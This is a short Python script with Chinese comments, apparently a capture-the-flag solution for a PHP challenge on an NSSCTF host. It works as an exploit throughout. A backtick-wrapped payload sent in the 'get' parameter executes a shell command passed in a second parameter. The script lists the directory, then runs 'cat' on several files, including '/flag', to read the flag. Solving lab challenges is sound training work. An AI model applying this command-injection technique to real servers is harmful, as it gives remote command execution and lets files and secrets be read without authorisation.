import requests

url = "http://node5.anna.nssctf.cn:27183/F1l1l1l1l1lag.php"

# 先用 ls 看看当前目录有什么文件
print("[*] 列出目录内容:")
r = requests.get(url, params={
    'get': '`$_GET[1]`;',
    '1': 'ls -la'
})
if '</code>' in r.text:
    result = r.text.split('</code>')[-1]
    print(result[:1000])
print("\n" + "="*50 + "\n")

# 读取所有可能的 flag 文件
files_to_try = ['F1l1l1l1l1lag.php', 'f14g.php', 'index.php', 'learning.php', 'start.php', '../flag', '/flag']

for filename in files_to_try:
    print(f"[*] 尝试读取: {filename}")
    r = requests.get(url, params={
        'get': '`$_GET[1]`;',
        '1': f'cat {filename}'
    })
    if '</code>' in r.text:
        result = r.text.split('</code>')[-1].strip()
        if result and len(result) > 10:
            print(f"结果: {result[:500]}")
            if 'flag' in result.lower() or 'NSS' in result:
                print(f"\n>>> 找到 flag! <<<\n{result}")
                break
    print()